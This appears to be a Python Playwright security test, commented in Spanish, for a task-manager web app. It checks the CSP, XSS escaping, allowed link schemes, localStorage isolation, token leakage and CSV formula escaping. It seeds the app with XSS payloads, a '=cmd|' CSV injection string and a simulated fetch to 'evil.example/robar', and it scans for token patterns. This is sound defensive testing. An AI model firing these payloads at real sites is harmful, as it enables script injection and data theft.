#!/usr/bin/env python3
"""Prueba automática de seguridad del Revisor de Tareas.

Comprueba, con Chromium sin interfaz (Playwright):
  1. Política de seguridad (CSP): activa, al día con los scripts y sin infracciones.
  2. Inyección de código (XSS): textos maliciosos en títulos, notas, etiquetas,
     proyectos, comentarios y enlaces se muestran como texto y no se ejecutan.
  3. Enlaces: solo http, https y mailto.
  4. Conexiones: al abrir y usar la app no se conecta a ningún otro dominio.
  5. localStorage: solo lee y escribe sus propias claves (revisorGeneral_…),
     nunca las de otras apps del dominio (p. ej. habitos_v1_hab).
  6. Secretos: los tokens de GitHub y Habitica no salen en la copia exportada,
     ni el token de Habitica se vuelve a mostrar en su campo; ningún token en
     el código ni en el historial de git.
  7. Exportación CSV: textos que empiezan por = + - @ llevan apóstrofo.

Uso (desde la carpeta del repositorio):
    pip install playwright
    python3 pruebas/prueba-seguridad.py
Si Chromium de Playwright no está instalado, usa la variable CHROME con la ruta
de un Chrome (por defecto prueba /usr/bin/google-chrome).
"""
import functools, http.server, json, os, pathlib, re, subprocess, sys, threading
from playwright.sync_api import sync_playwright

RAIZ = pathlib.Path(__file__).resolve().parent.parent
FALLOS = []


def ok(cond, texto):
    print(("  OK   " if cond else "  FALLO ") + texto)
    if not cond:
        FALLOS.append(texto)


# ---------- Comprobaciones estáticas ----------
def estaticas():
    print("Código y repositorio")
    html = (RAIZ / "index.html").read_text(encoding="utf-8")
    r = subprocess.run([sys.executable, str(RAIZ / "herramientas/actualizar-csp.py"), "--check"], capture_output=True, text=True)
    ok(r.returncode == 0, "las huellas SHA-256 de la CSP coinciden con los scripts")
    ok('http-equiv="Content-Security-Policy"' in html.split("<script", 1)[0], "la CSP va antes del primer script")
    ok(not re.search(r"<script[^>]*\bsrc=", html), "no carga scripts de fuera")
    ok("fonts.googleapis" not in html and "fonts.gstatic" not in html, "no usa Google Fonts")
    ok(not re.search(r"localStorage\.key\(|Object\.keys\(localStorage|localStorage\.length|for\s*\(\s*\w+\s+in\s+localStorage", html),
       "no recorre las claves de localStorage de otras apps")
    for k in re.findall(r"localStorage\.(?:getItem|setItem|removeItem)\('([^']+)'", html):
        ok(k.startswith("revisorGeneral_"), f"clave literal propia: {k}")
    hosts = set(re.findall(r"fetch\(\s*'https://([^/']+)", html)) | set(re.findall(r"'https://([^/']+)/api", html))
    ok(hosts <= {"api.github.com", "habitica.com"}, f"solo se conecta a GitHub y Habitica ({', '.join(sorted(hosts))})")
    patrones = r"github_pat_[A-Za-z0-9_]{20,}|gh[pousr]_[A-Za-z0-9]{30,}|AKIA[0-9A-Z]{16}|sk-[A-Za-z0-9]{20,}|AIza[0-9A-Za-z_-]{30,}|-----BEGIN [A-Z ]*PRIVATE KEY"
    try:
        hist = subprocess.run(["git", "-C", str(RAIZ), "log", "--all", "-p"], capture_output=True, text=True, errors="replace").stdout
    except FileNotFoundError:
        hist = ""
    todo = hist + "".join(p.read_text(encoding="utf-8", errors="replace") for p in RAIZ.rglob("*")
                         if p.is_file() and ".git" not in p.parts and p.suffix in (".html", ".js", ".json", ".md", ".webmanifest", ".py"))
    ok(not re.search(patrones, todo), "ningún token ni clave en el código ni en el historial de git")
    uuids = set(re.findall(r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}", todo)) - {"10000000-1000-4000-8000-100000000000", "11111111-2222-4333-8444-555555555555"}  # plantilla de newUuid y dato falso de esta prueba
    ok(not uuids, "ningún ID o token de Habitica (UUID) en el código ni en el historial")


# ---------- Datos maliciosos ----------
P = '<img src=x onerror="window.__pwned=(window.__pwned||0)+1">'
NOTAS = (P + "\n- [js](javascript:window.__pwned=1) [data](data:text/html,<script>window.__pwned=1</script>) "
         "[tel](tel:600000000) [vb](  JAVASCRIPT:window.__pwned=1) [ok](https://example.com/a?b=1) [mail](mailto:a@b.es)\n"
         '**<svg onload="window.__pwned=1">** *"><script>window.__pwned=1</script>* `<iframe srcdoc=x>`')
HOY = __import__("datetime").date.today().isoformat()


def estado():
    item = lambda i, **kw: {"id": f"it{i}", "title": P + f" tarea {i}", "notes": NOTAS, "link": "javascript:window.__pwned=1",
                           "tags": ["tx"], "priority": "alta", "status": "pending", "dueDate": HOY, "dueTime": "10:00",
                           "subtasks": [{"id": f"s{i}", "title": P, "done": False}],
                           "comments": [{"id": f"c{i}", "at": "2026-01-01T10:00:00.000Z", "text": NOTAS}],
                           "waitingFor": P, "pauseNote": P, "createdAt": "2026-01-01T10:00:00.000Z", **kw}
    return {"version": 11, "activeId": "p1",
            "projects": [{"id": "p1", "name": P + " proyecto", "items": [item(1), item(2, link="https://example.com/ok"), item(3, dueDate="")]},
                         {"id": "p2", "name": "=cmd|' /C calc'!A0", "items": [item(4)]}],
            "tags": [{"id": "tx", "name": P, "emoji": "", "bg": "red;background:url(https://evil.example/x)", "text": "#000000"}],
            "settings": {}, "archive": []}


INIT = """
if(!sessionStorage.getItem('__sembrado')){ sessionStorage.setItem('__sembrado','1');
  localStorage.setItem('habitos_v1_hab', JSON.stringify({user:'u',token:'TOKEN-DE-HABITOS-NO-TOCAR'}));
  localStorage.setItem('revisorGeneral_v9', %s);
  localStorage.setItem('revisorGeneral_v9_habitica', JSON.stringify({user:'11111111-2222-4333-8444-555555555555',token:'99999999-8888-4777-8666-TOKENHABREV0'.replace('TOKENHABREV0','555555555555'),name:'x'}));
  localStorage.setItem('revisorGeneral_v9_sync', JSON.stringify({token:'github_pat_PRUEBA_NO_REAL',pass:'contraseña-secreta-prueba',gistId:'',synced:false}));
}
window.__csp=[]; window.__keys=[];
document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.violatedDirective+' '+e.blockedURI));
for (const f of ['getItem','setItem','removeItem']) { const o=Storage.prototype[f];
  Storage.prototype[f]=function(k,...a){ if(this===window.localStorage) window.__keys.push(String(k)); return o.call(this,k,...a); }; }
"""

ESCANEO = """() => {
  const malos=[];
  for (const d of [document, ...[...document.querySelectorAll('dialog[open]')]].map(x=>x.ownerDocument||x)) {}
  document.querySelectorAll('*').forEach(e=>{
    for (const a of e.attributes) if (/^on/i.test(a.name)) malos.push(e.tagName+' '+a.name);
    if (['IMG','IFRAME','OBJECT','EMBED'].includes(e.tagName)) malos.push('etiqueta '+e.tagName);
    if (e.tagName==='SCRIPT' && !e.closest('head') && e.parentElement!==document.body) malos.push('script inyectado');
  });
  const hrefs=[...document.querySelectorAll('a[href]')].map(a=>a.getAttribute('href'));
  const malosHref=hrefs.filter(h=>!/^(https?:\\/\\/|mailto:|#|blob:)/i.test(h.trim()));
  return {malos, malosHref, hrefs, pwned: window.__pwned||0, scripts: document.scripts.length};
}"""


def servidor():
    h = functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(RAIZ))
    http.server.SimpleHTTPRequestHandler.log_message = lambda *a: None
    s = http.server.ThreadingHTTPServer(("127.0.0.1", 0), h)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    return s


def navegador(pw):
    ruta = os.environ.get("CHROME") or ("/usr/bin/google-chrome" if os.path.exists("/usr/bin/google-chrome") else None)
    try:
        return pw.chromium.launch()
    except Exception:
        return pw.chromium.launch(executable_path=ruta)


def en_navegador(pw, url, movil=False):
    nombre = "móvil" if movil else "PC"
    print(f"Navegador ({nombre})")
    b = navegador(pw)
    opts = dict(viewport={"width": 361, "height": 780}, is_mobile=True, has_touch=True, device_scale_factor=2) if movil \
        else dict(viewport={"width": 1440, "height": 900}, accept_downloads=True)
    ctx = b.new_context(service_workers="block", **opts)
    peticiones, errores = [], []
    ctx.on("request", lambda r: peticiones.append((r.url, r.headers.get("referer"))))
    # La sincronización está configurada con un token falso: GitHub se simula (401) y no sale nada a internet
    ctx.route("https://api.github.com/**", lambda r: r.fulfill(status=401, body="{}", headers={"Access-Control-Allow-Origin": "*"}))
    ctx.route(re.compile(r"^https?://(?!127\.0\.0\.1).*"), lambda r: r.abort())
    ctx.add_init_script(INIT % json.dumps(json.dumps(estado())))
    pg = ctx.new_page()
    pg.on("pageerror", lambda e: errores.append(str(e)))
    pg.goto(url)
    for _ in range(100):  # wait_for_function usa eval, que la CSP bloquea
        if pg.evaluate("!!(window.__revisor && window.__revisor.state)"): break
        pg.wait_for_timeout(100)
    pg.wait_for_timeout(800)
    ok(pg.evaluate("window.__revisor.state.projects.length") == 2, "la app arranca con la CSP y carga los datos")
    pg.evaluate("(()=>{const s=document.createElement('script'); s.textContent='window.__inl=1'; document.body.append(s); s.remove();})()")
    pg.wait_for_timeout(100)
    ok(pg.evaluate("window.__inl") is None, "la CSP bloquea un script en línea añadido (lo que haría un XSS)")
    ok(any("script-src" in v for v in pg.evaluate("window.__csp")), "el navegador avisa de ese bloqueo")
    pg.evaluate("window.__csp=[]")
    ok(pg.evaluate("document.fonts.check('16px \"Public Sans\"')"), "la tipografía propia carga")

    revisar = lambda donde: (lambda r: (ok(not r["malos"], f"{donde}: sin etiquetas ni atributos inyectados {r['malos'][:3]}"),
                                        ok(not r["malosHref"], f"{donde}: enlaces solo http/https/mailto {r['malosHref'][:3]}"),
                                        ok(r["pwned"] == 0, f"{donde}: ningún código inyectado se ha ejecutado")))(pg.evaluate(ESCANEO))
    revisar("lista del proyecto")
    hrefs = pg.evaluate(ESCANEO)["hrefs"]
    ok(any(h.startswith("https://example.com") for h in hrefs), "los enlaces https válidos sí se muestran")
    ok(pg.evaluate("[...document.querySelectorAll('a[href]')].some(a=>a.textContent==='tel'&&a.getAttribute('href'))") is False, "tel: no se convierte en enlace")
    for vista in ["kanban", "list"]:
        pg.evaluate(f"window.__revisor.setView('{vista}')"); pg.wait_for_timeout(200); revisar(f"vista {vista}")
    for modo in ["today", "week", "calendar", "tag"]:
        pg.evaluate(f"(()=>{{const u=window.__revisor.ui; u.mode='{modo}'; if('{modo}'==='tag') u.tagView='tx'; window.__revisor.setView(u.view);}})()")
        pg.wait_for_timeout(250); revisar(f"vista {modo}")
    pg.evaluate("window.__revisor.openModal(window.__revisor.state.projects[0].items[0])"); pg.wait_for_timeout(300)
    revisar("ficha de la tarea")
    pg.keyboard.press("Escape"); pg.wait_for_timeout(200)
    if not movil:
        pg.keyboard.press("p"); pg.wait_for_timeout(400); revisar("planificador"); pg.keyboard.press("Escape")
        md = pg.evaluate(f"window.__revisor.parseMD({json.dumps(NOTAS)})")
        ok("<img" not in md and "<svg" not in md and "<script" not in md and "<iframe" not in md, "parseMD escapa las etiquetas HTML")
        ok(not re.search(r'href="(?!https?:|mailto:)', md), "parseMD solo crea enlaces http/https/mailto")
        # Exportación JSON sin secretos
        with pg.expect_download() as d:
            pg.click("#exportBtn")
        txt = pathlib.Path(d.value.path()).read_text(encoding="utf-8")
        ok("github_pat_" not in txt and "contraseña-secreta" not in txt and "555555555555" not in txt and "TOKEN-DE-HABITOS" not in txt,
           "la copia exportada no lleva tokens ni contraseñas")
        st = pg.evaluate("JSON.stringify(window.__revisor.state)")
        ok("github_pat_" not in st and "555555555555" not in st, "el estado (lo que se sincroniza) no lleva tokens")
        # Campo del token de Habitica
        pg.click("#openSettingsBtn"); pg.wait_for_timeout(300)
        ok(pg.evaluate("document.getElementById('habToken').value") == "", "el token de Habitica guardado no se vuelve a mostrar")
        ok(pg.evaluate("document.getElementById('syncToken').value") == "", "el token de GitHub guardado no se vuelve a mostrar")
        pg.keyboard.press("Escape")
        # CSV
        pg.evaluate("""(()=>{const s=window.__revisor.state; s.focus=['=1+1','+1','-1','@SUMA(A1)','\\t=1',' =1','normal'].map((t,i)=>({id:'f'+i,at:'2026-01-01T10:00:00.000Z',sec:600,title:t,pname:'=HYPERLINK(\"http://x\")',full:true}));})()""")
        csv = pg.evaluate("window.__revisor.focusCsv()").lstrip("\ufeff").split("\r\n")[1:-1]
        celdas = [c.strip('"') for fila in csv for c in fila.split(";")[3:5]]
        ok(all(c.startswith("'") for c in celdas if c != "normal"), "CSV: = + - @ tabulador y espacios llevan apóstrofo delante")
        ok("normal" in celdas, "CSV: los textos normales no se tocan")
        # CSP corta conexiones a terceros aunque hubiera un fallo
        pg.evaluate("fetch('https://evil.example/robar').catch(()=>{})"); pg.wait_for_timeout(300)
        ok(any("connect-src" in v for v in pg.evaluate("window.__csp")), "la CSP bloquea conexiones a dominios no permitidos")
        pg.evaluate("window.__csp=window.__csp.filter(v=>!v.includes('evil.example'))")

    ok(pg.evaluate("window.__csp") == [], f"sin infracciones de la CSP en el uso normal {pg.evaluate('window.__csp')[:3]}")
    ok(not errores, f"sin errores de JavaScript {errores[:2]}")
    ajenas = [u for u, _ in peticiones if not re.match(r"^(https?://127\.0\.0\.1[:/]|https://api\.github\.com/|data:|blob:)", u)]
    ok(not ajenas, f"solo se conecta a la propia app y, con la sincronización activada, a api.github.com {ajenas[:3]}")
    ok(not any(ref for u, ref in peticiones if not u.startswith("http://127.")), "no envía la dirección de la app (Referer) a otros dominios")
    claves = set(pg.evaluate("window.__keys"))
    extra = {k for k in claves if not k.startswith("revisorGeneral_") and k != "__sembrado"}
    ok(not extra, f"solo usa sus claves de localStorage {sorted(extra)}")
    ok(pg.evaluate("localStorage.getItem('habitos_v1_hab')").find("TOKEN-DE-HABITOS") >= 0, "no toca las claves de otras apps")
    b.close()


def main():
    estaticas()
    s = servidor()
    url = f"http://127.0.0.1:{s.server_address[1]}/index.html"
    with sync_playwright() as pw:
        en_navegador(pw, url)
        en_navegador(pw, url, movil=True)
    s.shutdown()
    print()
    if FALLOS:
        print(f"{len(FALLOS)} comprobaciones han fallado.")
        return 1
    print("Todas las comprobaciones de seguridad han pasado.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
